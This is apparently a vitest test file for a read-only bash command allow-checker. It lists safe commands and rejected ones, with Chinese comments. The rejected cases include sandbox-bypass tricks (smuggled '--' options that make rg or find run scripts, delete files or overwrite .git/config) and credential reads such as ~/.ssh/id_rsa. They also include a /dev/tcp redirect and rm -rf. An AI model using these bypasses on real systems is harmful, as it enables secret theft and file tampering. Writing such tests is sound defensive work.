import { describe, expect, it } from 'vitest'
import { readOnlyBashAllowed } from './read-only-bash'

const CWD = '/proj'
const ok = (c: string): boolean => readOnlyBashAllowed(c, CWD)

describe('readOnlyBashAllowed —— 放的', () => {
  it.each([
    'cat README.md',
    'head -5 README.md',
    'head -n 20 src/a.ts',
    'tail -n 50 log.txt',
    'wc -l src/a.ts src/b.ts',
    'ls',
    'ls -la src',
    'pwd',
    'stat package.json',
    'du -sh .',
    "grep -rn 'foo bar' src",
    'grep -rn "TODO" src --include=*.ts',
    'rg -n foo src',
    'rg --glob=*.ts foo',
    "find . -name '*.ts' -type f",
    'find src -name "*.ts"',
    "rg foo -g '*.ts'",
    'rg foo src/*.ts',
    'wc -l *.ts',
    'cat *.md',
    'rg -tpy foo',
    'find src -maxdepth 2 -newer package.json',
    'sort a.txt | head',
    'sort --field-separator=, a.csv',
    'cat a | head -5',
    'ls src && cat package.json',
    'ls src; pwd',
    'cat a 2>/dev/null',
    'grep foo a 2>&1 | head',
    'diff a b',
    'echo hello',
    'which node',
    "tr 'a-z' 'A-Z'",
    'cut -f 1 data.csv',
    'cat a & cat b',
    'cat ./src/../README.md',
    'grep -- foo a.txt'
  ])('%s', (c) => {
    expect(ok(c)).toBe(true)
  })
})

describe('readOnlyBashAllowed —— 不放的', () => {
  it.each([
    // `--` 被前一个选项吃掉,后面的照样是选项(四条都真跑出过东西)
    ['rg -e -- --pre=sh x.sh', 'rg 把 x.sh 当脚本跑'],
    ["find x.sh -not -name -- -exec sh x.sh ';'", '执行脚本'],
    ['find x.sh -not -name -- -delete', '删文件'],
    ["find . -maxdepth 0 -not -name -- -fprintf .git/config '[core]'", '写文件'],
    ['sort --random-source -- -o .git/config payload', '写文件'],
    ['ls -- -weird-name', '同一条规矩,不分命令'],
    // 整个结构的重定向、循环变量、非 ASCII 空白
    ['{ cat payload; } 1<>.git/config', '<> 从头盖写'],
    ['for f in a; do cat payload; done 1<>.git/config', '同上'],
    ['for PATH in ./tools; do cat a.txt; done', '跑的是 ./tools/cat'],
    ['for x in $((PATH=5)); do cat a.txt; done', '算术里也能赋值'],
    ['rg x\u00a0-- --pre=sh x.sh', 'NBSP 不断词'],
    // 项目外
    ['cat /etc/passwd', '绝对路径在外面'],
    ['cat ../secret', '.. 出去'],
    ['cat src/../../x', '归一化后出去'],
    ['ls ~', '~ 展开到家目录'],
    ['cat ~/.ssh/id_rsa', '~ 展开'],
    ['grep -r foo /', '根目录'],
    ['grep --file=/etc/x a', '长选项的值在外面'],
    ['ls .*', '.* 在 bash 3.2 会匹配 ..'],
    ['cat src/.?', '.? 同理'],
    // shell 展开
    ['cat $HOME/x', '变量'],
    ['cat "$HOME/x"', '双引号里的变量'],
    ['cat `which x`', '反引号'],
    ['cat $(echo /etc/passwd)', '命令替换'],
    ['cat {a,b}', '花括号展开'],
    ['cat [ab]', '方括号'],
    ['cat a\\ b', '反斜杠'],
    // 写东西 / 执行东西
    ['cat a > b', '重定向写文件'],
    ['cat a >> b', '追加'],
    ['cat < /etc/passwd', '输入重定向'],
    ['echo x >/dev/tcp/1.2.3.4/80', '不认的重定向'],
    ['cat a & rm b', '后台 & 后面那条不在名单里'],
    ['ls -- ../x', '-- 之后照样当路径判'],
    ['find . -delete', 'find 删'],
    ['find . -exec rm {} ;', 'find 执行'],
    ['find . -execdir sh ;', 'find 执行'],
    ['find . -fprint out', 'find 写文件'],
    ["find . '-exec' rm '{}' ';'", '引号包起来的 -exec'],
    ['sort -o out a', 'sort 写文件'],
    ['sort -ro out a', '并写的短选项里带 o'],
    ['sort --output=out a', 'sort 长选项'],
    ['sort --outp=out a', 'getopt 缩写'],
    ['sort --compress-program=sh a', 'sort 执行'],
    ['sort -T dir a', 'sort 临时目录'],
    ['rg --pre=sh foo', 'rg 预处理器'],
    ['rg --pre sh foo', 'rg 预处理器(分开写)'],
    ['rg --pre-glob=* foo', 'rg 预处理器'],
    ['rg --hostname-bin=./x foo', 'rg 跑程序拿主机名'],
    ['rg --hostname-bin ./x foo', 'rg 跑程序拿主机名(分开写)'],
    ['rg --search-zip foo', 'rg 调解压程序'],
    ['rg -nz foo', 'rg 调解压程序(并写)'],
    ['uniq a out', 'uniq 第二个参数是输出文件'],
    ['uniq - .git/config', '`-` 是标准输入,第二个还是输出文件'],
    ['cat a.txt | uniq - .git/config', '管道喂进去、写到第二个参数'],
    ['uniq *.txt', '展开成两个词时第二个就是输出文件'],
    ['sort a.txt | uniq -c', 'uniq 整个不在名单里'],
    ['wc --files0-from=list', '读哪些文件写在另一个文件里'],
    ['du --files0-from=list', '同上'],
    ['sort --files0-from=list', '同上,而且会把内容打出来'],
    ['sort --files0=list', 'getopt 缩写'],
    ['find -files0-from list', '同上'],
    ['rg foo *', '仓库里名叫 --pre=sh 的文件会变成选项'],
    ["rg foo ''*", '垫一个空引号也一样'],
    ['sort *', '同上(--compress-program=…、-o…)'],
    ['find *', '同上(-delete)'],
    ['find . -name *.ts', '没加引号的通配:展开成什么由文件名决定'],
    ['cat <<EOF\nx\nEOF', 'heredoc'],
    // 不在名单里
    ['git status', 'git 会照仓库配置跑外部程序'],
    ['git log', 'git'],
    ['sed -n 1p a', 'sed 能写能执行'],
    ['awk 1 a', 'awk system()'],
    ['env', '环境变量 → 密钥'],
    ['printenv', '同上'],
    ['jq . a.json', 'jq 的 $ENV'],
    ['xargs cat', 'xargs'],
    ['cd src && cat a', 'cd 改了基准'],
    ['npm test', '名单外'],
    ['/bin/cat a', '绝对路径的命令'],
    ['FOO=1 cat a', '前置赋值'],
    ['cat a | sh', '管道的一段不在名单里'],
    ['ls && rm -rf x', '&& 后面不在名单里'],
    // 怪形状 / 空
    ['', '空'],
    ['   ', '空白'],
    ["cat 'unterminated", '引号不闭合'],
    ['cat -f/etc/x', '贴着值的短选项']
  ])('%s(%s)', (c) => {
    expect(ok(c)).toBe(false)
  })

  it('cwd 为空不放', () => {
    expect(readOnlyBashAllowed('cat a', '')).toBe(false)
  })
})
